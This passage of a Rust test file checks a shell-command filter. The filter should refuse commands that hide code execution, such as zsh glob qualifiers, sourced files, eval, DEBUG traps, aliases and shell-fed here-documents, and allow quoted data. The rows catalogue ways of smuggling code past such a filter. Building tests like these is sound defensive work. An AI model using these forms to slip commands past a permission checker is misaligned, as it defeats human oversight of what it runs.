        "zsh <<'E'\nprint *(e:'cd @A':)\ntee config.toml\nE",
        "cat <<E\n$(print *(e:'cd @A':); tee config.toml)\nE",
    ];
    let allowed: Vec<&str> = rows
        .into_iter()
        .filter(|c| !refused_13972(&fx, c))
        .collect();
    assert!(allowed.is_empty(), "allowed: {allowed:#?}");
}

/// Ruling D-13972i: resetting or ignoring a trap runs nothing. A body beside
/// the reset still counts.
#[test]
fn a_reset_or_ignored_trap_is_not_unseen_code_13972() {
    let fx = fixture();
    all_allowed(
        &fx,
        &[
            "trap - EXIT; tee zzz.txt",
            "trap -- - EXIT INT; tee zzz.txt",
            "trap 'echo hi' EXIT; trap - EXIT; tee zzz.txt",
            "trap '' INT; tee zzz.txt",
        ],
    );
    for command in [
        "trap 'cd @A' DEBUG; trap - EXIT; tee zzz.txt",
        "trap -- 'cd @A' DEBUG; tee zzz.txt",
    ] {
        assert!(refused_13972(&fx, command), "allowed: {command}");
    }
}

/// Ruling D-13972i: a line of a quoted message that ends in `).` sources no
/// file. A live `x).` after such a message still does.
#[test]
fn a_quoted_message_line_sources_no_file_13972() {
    let fx = fixture();
    all_allowed(
        &fx,
        &[
            "x.sh send \"it works (see above).\nNext line.\"\necho x >> notes.md",
            "x.sh send \"First line\nit works (see above).\nLast.\"; echo x >> notes.md",
            "x.sh send 'First\nit works (a; b).\nLast.'; echo x >> notes.md",
        ],
    );
    for command in [
        "x.sh send \"First\n(a).\nLast\"\ncase x in\nx). ./x.sh;;\nesac\ntee zzz.txt",
        "# it's\ncase x in\nx). ./x.sh;;\nesac\n# it's\ntee zzz.txt",
    ] {
        assert!(refused_13972(&fx, command), "allowed: {command}");
    }
}

/// Commands that each hold a closed here-document no shell reads: one or
/// more, `<<-`, bare and quoted delimiters, an apostrophe in the body, one in
/// a `$( )`, one after a multi-line quoted argument, and an empty body.
const CLOSED_HEREDOCS: [&str; 9] = [
    "cat > a.md <<'E'\ntext\nE\n",
    "cat > a.md <<E\nit's text\nE\n",
    "cat > a.md <<-'E'\n\ttext\n\tE\n",
    "cat > a.md << \"E\"\ntext\nE\n",
    "cat > a.md <<'E'\none\nE\ncat > b.md <<'F'\ntwo\nF\n",
    "x.sh \"$(cat <<'E'\ntext\nE\n)\"\n",
    "x.sh 'First\nLast' - <<'E'\ntext\nE\n",
    "cat - <<'E' <<'F'\nE\ntext\nF\n",
    "python3 - 2>&1 <<'E' | tail -1\ntext\nE\n",
];

/// The rows of `heredocs` crossed with `rests`.
fn beside(heredocs: &[&str], rests: &[&str]) -> Vec<String> {
    let mut rows = Vec::new();
    for rest in rests {
        rows.extend(heredocs.iter().map(|heredoc| format!("{heredoc}{rest}")));
    }
    rows
}

/// #13972: a closed here-document leaves the text outside it as it was, so a
/// quoted list there is data, in the `$( )` that holds the body too.
#[test]
fn a_quoted_list_beside_a_closed_heredoc_is_data_13972() {
    let mut rows = beside(
        &CLOSED_HEREDOCS,
        &[
            "jq -r '.[] | \"\\(.file_name)\"' a.json; echo x >> notes.md",
            "grep -nE 'x(e|es)' a.txt > hits.txt",
        ],
    );
    rows.push("B=$(jq -r '\"\\(.file_name)\"' - <<'E'\n{}\nE\n)\necho x >> notes.md".to_owned());
    let rows: Vec<&str> = rows.iter().map(String::as_str).collect();
    all_allowed(&fixture(), &rows);
}

/// #13972: a line of a quoted message that ends in `).` still sources no file
/// when a here-document follows it on the message's own command.
#[test]
fn a_heredoc_after_a_quoted_message_sources_no_file_13972() {
    let message = "x.sh send \"First\nit works (a; b).\nLast.\" - <<'E'\ntext\nE\n";
    all_allowed(
        &fixture(),
        &[
            &format!("{message}echo x >> notes.md"),
            &format!("{message}grep -nE 'x(e|es)' a.txt > hits.txt"),
        ],
    );
}

/// #13972: the source-word reading alone. No row holds a `(`, so the
/// glob-qualifier reading ends before it looks at a here-document.
#[test]
fn a_message_line_beside_a_closed_heredoc_sources_no_file_13972() {
    let rows = beside(
        &[
            "cat > a.md <<'E'\ntext\nE\n",
            "cat > a.md <<-E\n\ttext\n\tE\n",
        ],
        &["x.sh send \"First\nstep b).\nLast.\"; echo x >> notes.md"],
    );
    let rows: Vec<&str> = rows.iter().map(String::as_str).collect();
    all_allowed(&fixture(), &rows);
}

/// #13972: a shell reads this body, so the write readers judge the body apart
/// from its operator line; the message on that command stays text.
#[test]
fn a_message_on_a_shell_heredoc_command_sources_no_file_13972() {
    all_allowed(
        &fixture(),
        &["NOTE=\"First\nstep b).\nLast.\" bash -s <<'E'\nhello\nE\necho x >> notes.md"],
    );
}

/// #13972: a function the command defines may hand its here-document to a
/// shell, so a live qualifier in that body counts, alone or beside another
/// here-document. A function whose name only ends the same way does not.
#[test]
fn a_heredoc_a_defined_function_reads_is_judged_13972() {
    let fx = fixture();
    let body = "f <<'E'\nprint *(e:'cd @A':)\ntee config.toml\nE\necho x >> notes.md";
    for command in [
        format!("cat > a.md <<'D'\ntext\nD\nf() {{ zsh; }}\n{body}"),
        format!("f() {{ zsh; }}\n{body}"),
        format!("function f {{ zsh; }}\n{body}"),
    ] {
        assert!(refused_13972(&fx, &command), "allowed: {command}");
    }
    // Whatever stands beside the function, its body goes the way of a body
    // handed to `zsh`.
    let define = "f() { zsh; }\n";
    let live = "print *(e:'cd @A':)\ntee config.toml\nE\n";
    let string = "zsh -c \"print *(e:'cd @A':); tee config.toml\"\nE\n";
    let rows = beside(
        &["cat > a.md <<'D'\ntext\nD\n", ""],
        &[
            &format!("{define}bash x.sh; f <<'E'\n{live}"),
            &format!("{define}f <<'E'\n{string}"),
            &format!("{define}<<'E' f\n{live}"),
            &format!("{define}cat <<'E' | f\n{live}"),
            &format!("{define}cat <<'C' > b.md; f <<'E'\none\nC\n{live}"),
            &format!("{define}B=\"$(f <<'E'\n{live})\"\n"),
            &format!("{define}f $(date; ls) <<'E'\n{live}"),
            &format!("{define}f \"one\ntwo\" <<'E'\n{live}"),
            &format!("{define}while read -r l; do\nf\ndone <<'E'\n{live}"),
            &format!("bash <<'O'\n{define}f <<'E'\n{live}O\n"),
            &format!("{define}f <<'E'\nf <<'I'\nprint *(e:'cd @A':)\nI\nE\n"),
            // The reader gives up on these bodies: the wide reading counts.
            &format!("{define}f <<'E'\necho \"open\n{live}"),
            &format!("{define}f <<'E'\necho `open\n{live}"),
        ],
    );
    for row in rows {
        let command = format!("{row}echo x >> notes.md");
        assert!(refused_13972(&fx, &command), "allowed: {command}");
    }
    let prose = "cat > b.md <<'E'\nsee f(e.g. this)\nE\necho x >> notes.md";
    all_allowed(
        &fx,
        &[
            &format!("function fg_x {{ ls; }}\nnf() {{ ls; }}\n{body}"),
            // Prose that `cat` reads is data beside a function call too.
            &format!("{define}f one; {prose}"),
            // Python reads this body, in the function's own definition.
            "mk() { python3 - <<'E'\ny(e:1)\nE\n}\nmk\necho x >> notes.md",
            &format!("case x in x) true;; esac\nbash x.sh; {prose}"),
        ],
    );
}

/// #13972: live code beside a closed here-document is still unseen code, and
/// so is code in a body that the shell or a shell program runs.
#[test]
fn live_code_beside_a_closed_heredoc_is_refused_13972() {
    let fx = fixture();
    let rows = beside(
        &CLOSED_HEREDOCS,
        &[
            "print *(e:'cd @A':); tee config.toml",
            ". ./x.sh; tee zzz.txt",
            "source ./x.sh; tee zzz.txt",
            "case x in x). ./x.sh;; esac; tee zzz.txt",
            "eval \"$X\"; tee zzz.txt",
            "trap 'cd @A' DEBUG; tee zzz.txt",
            "alias h='cd @A'; tee zzz.txt",
            "cat <<G\n$(. ./x.sh; tee config.toml)\nG",
            "cat <<G\n`. ./x.sh; tee config.toml`\nG",
            "cat <<G\n$(print *(e:'cd @A':); tee config.toml)\nG",
            "zsh <<'G'\nprint *(e:'cd @A':)\ntee config.toml\nG",
            "bash <<'G'\n. ./x.sh\ntee config.toml\nG",
        ],
    );
    let allowed: Vec<&String> = rows.iter().filter(|c| !refused_13972(&fx, c)).collect();
    assert!(allowed.is_empty(), "allowed: {allowed:#?}");
}

/// #13972: a here-document with no closing line keeps the wide reading, which
/// counts quoted text; so does one after a closed here-document.
#[test]
fn an_unterminated_heredoc_keeps_the_wide_reading_13972() {
    let fx = fixture();
    let rows = beside(
        &["", "cat > a.md <<'D'\ntext\nD\n"],
        &[
            "cat <<'E'\ntext\ngrep -nE 'x(e|es)' a.txt > hits.txt",
            "cat <<E\nx.sh send \"First\nstep b).\nLast.\"; echo x >> notes.md",
            "B=$(cat <<'E'\ntext\n)\ngrep -nE 'x(e|es)' a.txt > hits.txt",
        ],
    );
    let allowed: Vec<&String> = rows.iter().filter(|c| !refused_13972(&fx, c)).collect();
    assert!(allowed.is_empty(), "allowed: {allowed:#?}");
}
